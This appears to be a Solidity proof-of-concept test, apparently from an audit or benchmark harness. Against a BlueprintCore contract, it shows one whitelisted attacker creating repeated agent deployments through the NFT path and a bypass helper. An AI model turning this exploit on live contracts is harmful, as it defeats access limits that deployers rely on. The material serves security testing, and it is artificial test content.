// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_96_L04_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private constant ATTACKER = address(0xBEEF);
    bytes32 private constant P1 = bytes32(uint256(1));
    bytes32 private constant P2 = bytes32(uint256(2));
    bytes32 private constant P3 = bytes32(uint256(3));
    string private constant PROP = "proposal";
    string private constant URL = "https://example.com";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(ATTACKER);
        nft.mint(ATTACKER, 1);
        nft.mint(ATTACKER, 2);
        nft.mint(ATTACKER, 3);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        vm.prank(ATTACKER);
        blueprint.createAgentWithNFT(P1, PROP, address(0), URL, 1);

        assertEq(
            uint256(blueprint.whitelistUsers(ATTACKER)),
            uint256(BlueprintCore.Status.Issued),
            "whitelist consumed by NFT path"
        );

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (P2, PROP, address(0), URL, 2)
        );
        vm.startPrank(ATTACKER);
        bool ok = _bypass("whitelistedUserRepeatsAgentViaNFT", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.totalDeploymentRequest(), 2, "second agent not created");

        vm.prank(ATTACKER);
        blueprint.createAgentWithWhitelistUsers(P3, PROP, address(0), URL, 3);

        assertEq(blueprint.totalDeploymentRequest(), 3, "whitelist agent not created");
        assertEq(
            uint256(blueprint.whitelistUsers(ATTACKER)),
            uint256(BlueprintCore.Status.Pickup),
            "whitelist not consumed"
        );
    }
}
